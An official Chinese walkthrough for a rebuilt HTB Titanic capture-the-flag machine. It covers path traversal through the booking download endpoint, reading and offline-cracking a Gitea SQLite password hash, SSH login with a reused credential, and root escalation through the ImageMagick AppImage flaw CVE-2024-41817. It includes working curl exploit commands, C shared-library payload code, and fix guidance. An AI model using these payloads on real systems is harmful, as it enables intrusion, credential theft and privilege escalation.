# HTB Titanic — 官方题解母稿

<!-- TTP-WRITEUP:COMMON:BEGIN -->
## 原题与 TTP 扩展范围

Titanic 是一台 HTB Linux / Easy 靶机。TryToPwn 使用单个 Ubuntu 22.04 Docker 目标复现预订业务、开发用 Gitea、SSH 用户访问和 ImageMagick AppImage 本地提权路径。靶机没有特权容器、Docker Socket、宿主机挂载或容器逃逸环节。

公开入口：

- `titanic.htb`：邮轮预订应用，HTTP TCP/80
- `dev.titanic.htb`：开发用 Gitea，仍通过 Apache TCP/80 的独立 VHost 访问
- SSH：TCP/22，凭据恢复后登录 `developer`

Ubuntu 22.04 是基于服务版本指纹及公开资料确定的复现基线。原机的 `/etc/os-release` 未独立取回，因此不声称发行版镜像逐字节一致。原始 Flask 源码仓库当前无法独立下载；预订应用依据公开源码片段和观察到的业务行为重建。Gitea 使用官方 1.22.1 二进制和真实 SQLite 数据库；MySQL Compose 文件仅保留为公开仓库内容，不启动 MySQL 守护进程，因为实际攻击链读取的是 Gitea SQLite。

**原始 HTB Titanic 只有 User 与 Root 两个已证实的 Flag 边界。TryToPwn 0.2.0 保留原有两枚 Flag 的值和攻击路径，并增加两个明确标注为 TTP 教学扩展的目标：预订运营档案与 Gitea 私有运维仓库。新增目标不是对原题内容的归因，也不是独立的静态 Flag 接口。**

## 参考资料

- [Hack The Box — Titanic](https://www.hackthebox.com/machines/titanic)
- [Xan — HTB Titanic](https://xanruth.github.io/posts/hackthebox-titanic/)
- [0xJB — Titanic](https://01xjb.github.io/writeups/hackthebox/linux/easy/titanic/)
- [ImageMagick 官方安全公告 GHSA-8rxc-922v-phg8](https://github.com/ImageMagick/ImageMagick/security/advisories/GHSA-8rxc-922v-phg8)
- [NVD — CVE-2024-41817](https://nvd.nist.gov/vuln/detail/CVE-2024-41817)
- [ImageMagick 7.1.1-35 AppRun 源码](https://github.com/ImageMagick/ImageMagick/blob/3b22378a23d59d7517c43b65b1822f023df357a0/app-image/AppRun)
- [Gitea 1.22.1 PBKDF2 实现](https://github.com/go-gitea/gitea/blob/v1.22.1/modules/auth/password/hash/pbkdf2.go)

## 攻击链概览

```text
public Gitea docker-config repository
  -> booking-export.env.example reveals archive location
  -> booking /download absolute-path traversal
  -> protected booking reconciliation archive / Archive Flag
  -> live Gitea SQLite database
  -> PBKDF2-HMAC-SHA256 offline recovery
  -> authenticated private ops-runbook repository / Gitea Flag
  -> SSH developer / User Flag
  -> root cron + ImageMagick AppImage CVE-2024-41817 / Root Flag
```

0.2.0 共四枚独立 Flag：Archive、Gitea、User、Root。Archive 对应真实的非公开预订对账 JSON 档案；Gitea 对应真实私有仓库中的运维记录；User 对应 `developer` 的 SSH 账户；Root 对应目标容器 UID 0 的受保护文件。每个目标均由独立非特权攻击端从玩家可达入口获取，并与不可变 Manifest 精确比较。
<!-- TTP-WRITEUP:COMMON:END -->

<!-- TTP-WRITEUP:STAGE:BEGIN booking-archive-flag -->
## 第一阶段：预订运营档案与绝对路径文件读取

### 从公开部署资料定位业务档案

先访问开发用 Gitea VHost，浏览公开的 `docker-config` 仓库。仓库中除了服务 Compose 配置，还包含 `backup/booking-export.env.example`。这是内部预订对账导出的部署配置样例，其中记录了档案位置：

```sh
$ curl -s -H 'Host: dev.titanic.htb' \
  'http://titanic.htb/api/v1/repos/developer/docker-config/contents/backup/booking-export.env.example?ref=main' \
  | jq -r '.content' | base64 -d
# Internal booking-reconciliation export configuration.
BOOKING_ARCHIVE_PATH=/var/backups/titanic/booking-archive.json
RETENTION_DAYS=30
EXPORT_OWNER=root
```

该配置本身不是 Flag，也没有直接暴露档案内容；它提供了后续验证数据访问边界所需的部署线索。

### 利用票据下载读取内部档案

正常预订会生成 JSON 票据，下载链接形如 `/download?ticket=<uuid>.json`。公开应用源码中的下载处理器将用户提供的 `ticket` 直接传给：

```python
json_filepath = os.path.join(str(TICKETS_DIR), ticket)
```

Python 的 `os.path.join` 有一个关键语义：当后续参数是绝对路径时，前面的目录参数会被丢弃。因此，这个下载处理器没有将读取范围限制在票据目录。将公开配置中的档案路径作为参数：

```sh
$ curl --get --data-urlencode 'ticket=/var/backups/titanic/booking-archive.json' \
  -H 'Host: titanic.htb' http://titanic.htb/download
```

`/var/backups/titanic/booking-archive.json` 是真实的 JSON 业务档案，不是接口根据参数拼接的模拟响应。它位于 Web 静态目录之外，目录权限为 `root:www-data 0750`，文件为 `root:www-data 0440`：Flask 的 `www-data` 服务账户可以读取它，但普通 HTTP 静态路由不会直接公开它。漏洞使玩家能够借用应用进程的文件读取权限，跨越原本的下载目录边界。

### 漏洞根因与修复

问题不在于 `send_file` 本身，而在于应用将不可信路径作为 `os.path.join` 的后续参数，且没有检查最终规范化路径是否仍位于允许目录内。修复时应只接受服务端生成的票据 ID，从受控映射中取得文件；如果业务确实需要路径参数，则必须解析最终路径并确认它仍位于票据目录下。对敏感档案还应使用独立服务身份或更严格的目录权限，避免 Web 进程拥有不必要的读取权限。
<!-- TTP-WRITEUP:STAGE:END booking-archive-flag -->

<!-- TTP-WRITEUP:STAGE:BEGIN gitea-private-flag -->
## 第二阶段：Gitea SQLite 凭据恢复与私有仓库访问

### 从真实 Gitea 数据库恢复开发者凭据

公开 `docker-config` 仓库的配置说明 Gitea 数据保存在 `/home/developer/gitea/data`。复用前一阶段已经验证的绝对路径读取行为，下载正在运行的 SQLite 数据库：

```sh
$ curl --get --data-urlencode \
  'ticket=/home/developer/gitea/data/gitea/gitea.db' \
  -H 'Host: titanic.htb' http://titanic.htb/download -o gitea.db
$ file gitea.db
gitea.db: SQLite 3.x database
$ sqlite3 gitea.db "SELECT lower_name,passwd,salt,passwd_hash_algo FROM user WHERE lower_name='developer';"
developer|<derived-key>|<hex-salt>|pbkdf2$50000$50
```

这是 Gitea 1.22.1 正在使用的数据库。账户哈希采用 PBKDF2-HMAC-SHA256，迭代次数为 50,000，派生密钥长度为 50 字节。Gitea 将 16 字节随机 Salt 保存为 32 个十六进制字符；校验时会先对 Salt 字符串进行十六进制解码，再传给 PBKDF2。若直接将十六进制字符当作 Salt 字节，离线计算结果会不匹配。

可按 Gitea 的实际格式验证候选口令：

```python
import hashlib

candidate = "candidate-password"
salt_hex = "database-salt"
iterations = 50000
key_length = 50

digest = hashlib.pbkdf2_hmac(
    "sha256",
    candidate.encode(),
    bytes.fromhex(salt_hex),
    iterations,
    dklen=key_length,
).hex()

print(digest)
```

将计算结果与 `passwd` 字段比较，恢复开发者口令。这里并不是 PBKDF2 算法被破解，而是可读取的密码哈希允许离线猜测。

### 验证 Gitea 的私有仓库访问边界

使用恢复出的凭据访问 Gitea API。匿名请求不能读取 `ops-runbook`，而开发者身份可以：

```sh
$ curl -i -H 'Host: dev.titanic.htb' \
  http://titanic.htb/api/v1/repos/developer/ops-runbook
HTTP/1.1 404 Not Found

$ curl -s -u developer:<recovered-password> -H 'Host: dev.titanic.htb' \
  http://titanic.htb/api/v1/repos/developer/ops-runbook | jq '{name,private}'
{
  "name": "ops-runbook",
  "private": true
}
```

继续读取私有仓库中的事件响应文档：

```sh
$ curl -s -u developer:<recovered-password> -H 'Host: dev.titanic.htb' \
  'http://titanic.htb/api/v1/repos/developer/ops-runbook/contents/runbooks/incident-response.md?ref=main' \
  | jq -r '.content' | base64 -d
# Incident Response

Quarterly recovery validation for the developer team.

Recovery reference: <Gitea Flag>
```

这枚 Flag 不在公开仓库，也不能通过 Web 服务账户直接读取 Gitea 的 Git 对象目录。靶机将 `/home/developer/gitea/data/git` 与其仓库父目录限制为 `developer:developer 0750`，使 Flask 的 `www-data` 无法绕过 Gitea 的私有仓库授权；Gitea 服务自身仍以 `developer` 身份正常访问仓库。玩家必须先恢复凭据，再通过真实 Gitea 身份验证访问私有资源。

### 漏洞根因与修复

这一阶段由多个信任边界串联而成：文件读取暴露 SQLite 数据库，数据库包含可离线猜测的密码哈希，开发者凭据又在 Gitea 与 SSH 之间复用。修复应首先消除任意文件读取；其次限制数据库文件对 Web 服务账户的可读性，使用强而唯一的口令，并避免同一凭据跨应用和系统账户复用。私有仓库的底层文件权限也应与应用层授权保持一致，不能只依赖 Gitea 页面上的私有标记。
<!-- TTP-WRITEUP:STAGE:END gitea-private-flag -->

<!-- TTP-WRITEUP:STAGE:BEGIN user-flag -->
## 第三阶段：SSH Developer 用户访问与 User Flag

开发者凭据不仅可用于 Gitea，也被复用于目标系统的 `developer` SSH 账户。使用恢复出的口令建立 SSH 会话：

```sh
$ ssh developer@titanic.htb
developer@titanic:~$ whoami
developer
developer@titanic:~$ id
uid=1000(developer) gid=1000(developer) groups=1000(developer)
developer@titanic:~$ cat /home/developer/user.txt
<完整 User Flag>
```

这一步验证的是实际 SSH 身份认证和用户文件权限，不是直接将 SQLite 中的账户记录当作系统登录凭据。User Flag 位于 `/home/developer/user.txt`，权限为 `developer:developer 0400`。该 Flag 沿用原始 0.1.0 发布值，没有因扩展版本而轮换。
<!-- TTP-WRITEUP:STAGE:END user-flag -->

<!-- TTP-WRITEUP:STAGE:BEGIN root-flag -->
## 第四阶段：Root Cron 与 ImageMagick AppImage 共享库搜索路径

### 检查本机计划任务

在 SSH 的 `developer` 会话中，先枚举可访问的计划任务和脚本。目标上的图像元数据脚本位于：

```text
/opt/scripts/identify_images.sh
```

脚本内容为：

```bash
cd /opt/app/static/assets/images
truncate -s 0 metadata.log
find /opt/app/static/assets/images/ -type f -name "*.jpg" | xargs /usr/bin/magick identify >> metadata.log
```

它会进入图片目录，清空元数据日志，再使用 ImageMagick 的 `identify` 子命令处理所有 JPG 文件。对应的 cron 配置以 root 身份每分钟执行该脚本：

```text
* * * * * root /opt/scripts/identify_images.sh
```

开发者不能修改脚本本身，但图片目录的权限值得进一步检查：

```sh
stat -c '%U:%G %a %n' /opt/app/static/assets/images
```

目录属于 `root:developer`，权限为 `0770`。因此，`developer` 可以在 root 定时任务执行 ImageMagick 时控制它的当前工作目录内容。这形成了一个权限边界：root 进程会在一个低权限用户可写的目录中启动图像处理程序。

### 确认受影响的 ImageMagick 构建

检查程序版本：

```sh
/usr/bin/magick --version
```

目标使用官方 ImageMagick 7.1.1-35 AppImage。这里必须区分 AppImage 与 Ubuntu 软件仓库中的普通 ImageMagick 包：CVE-2024-41817 的根因位于这个 AppImage 自带的 `AppRun` 包装脚本，不能仅凭上游版本号相同就认为发行版包具有相同行为。

官方 AppRun 在设置 `MAGICK_CONFIGURE_PATH` 和 `LD_LIBRARY_PATH` 时，会把若干目录拼接到环境变量中。其中一部分配置目录仍引用旧的 `7.0.9` 路径；这些目录不存在时，`readlink -f` 会产生空路径分量。此外，当原有 `LD_LIBRARY_PATH` 未设置时，拼接结果会留下一个尾部冒号。

在 Linux 动态链接器的搜索路径语义中，空路径分量表示当前工作目录。由于 root cron 启动 ImageMagick 时的当前目录正是开发者可写的图片目录，动态链接器可能从该目录加载攻击者放置的共享库。这属于 CWE-427：Uncontrolled Search Path Element。

### 通过真实计划任务读取 Root Flag

这条路径不需要获得交互式 root shell。攻击端使用前一阶段恢复的 developer 凭据，将名为 `libxcb.so.1` 的共享库上传到图片目录。真实 root cron 随后调用官方 ImageMagick AppImage；AppRun 中的空 `LD_LIBRARY_PATH` 路径分量使动态链接器把当前工作目录纳入共享库搜索路径。

共享库构造函数在 ImageMagick 进程启动时以 UID 0 执行。它打开权限为 `root:root 0400` 的 `/root/root.txt`，将内容写入 `/home/developer/appimage-root-proof`，再把证明文件设为 `0644`。这是由攻击载荷创建的临时取回通道，不是靶机预先提供的 Flag 接口。

用于复现该行为的共享库核心代码如下：

```c
#include <stdio.h>
#include <sys/stat.h>

__attribute__((constructor)) static void retrieve_root_flag(void) {
    FILE *src = fopen("/root/root.txt", "r");
    FILE *dst = fopen("/home/developer/appimage-root-proof", "w");
    if (src == NULL || dst == NULL) return;
    int ch;
    while ((ch = fgetc(src)) != EOF) fputc(ch, dst);
    fclose(src);
    fclose(dst);
    chmod("/home/developer/appimage-root-proof", 0644);
}
```

在 developer 会话中编译并上传：

```sh
$ gcc -shared -fPIC -O2 -o libxcb.so.1 root-read.c
$ scp libxcb.so.1 developer@titanic.htb:/opt/app/static/assets/images/libxcb.so.1
```

等待真实 root cron 再次执行图像处理任务，然后读取由 root 创建的证明文件：

```sh
$ ssh developer@titanic.htb 'stat -c "%u:%g:%a" /home/developer/appimage-root-proof'
0:0:644
$ ssh developer@titanic.htb 'cat /home/developer/appimage-root-proof'
```

独立玩家 E2E 以同样的玩家权限上传共享库、等待计划任务并读取证明文件；攻击端将完整内容与版本化 Release Manifest 中的 Root Flag 精确比较，测试不在日志中打印 Flag 值。测试完成后，攻击端删除上传的共享库和证明文件，避免残留载荷影响后续计划任务。

### Root Flag 验证边界

这里验证的是通过真实 CVE-2024-41817 权限边界，在 root 进程上下文读取受保护的 Root Flag，并经攻击者可读的文件取回；它不是通过 `docker exec`、挂载目标文件或直接读取 Manifest 取得 Flag，也不意味着获得了交互式 root shell。

## 漏洞根因与修复

根因是高权限程序使用了包含空路径分量的动态库搜索路径，同时在低权限用户可写的当前工作目录中运行。修复应升级到已修复的 ImageMagick AppImage 版本（7.1.1-36 或更高版本），并确保 AppRun 不会将空路径分量加入 `LD_LIBRARY_PATH` 或 `MAGICK_CONFIGURE_PATH`。即使升级，也应避免 root 计划任务在低权限用户可写的目录中执行外部程序。

对于计划任务，应将输入目录与程序工作目录分离：root 任务只读取由低权限服务账户写入、但不能控制加载路径或配置搜索路径的内容；对文件使用安全的目录句柄和权限策略；清晰限制服务账户对 root 任务使用目录的写权限。单纯把脚本设为 root 所有并不能修复它依赖的目录和动态链接器信任边界。
<!-- TTP-WRITEUP:STAGE:END root-flag -->
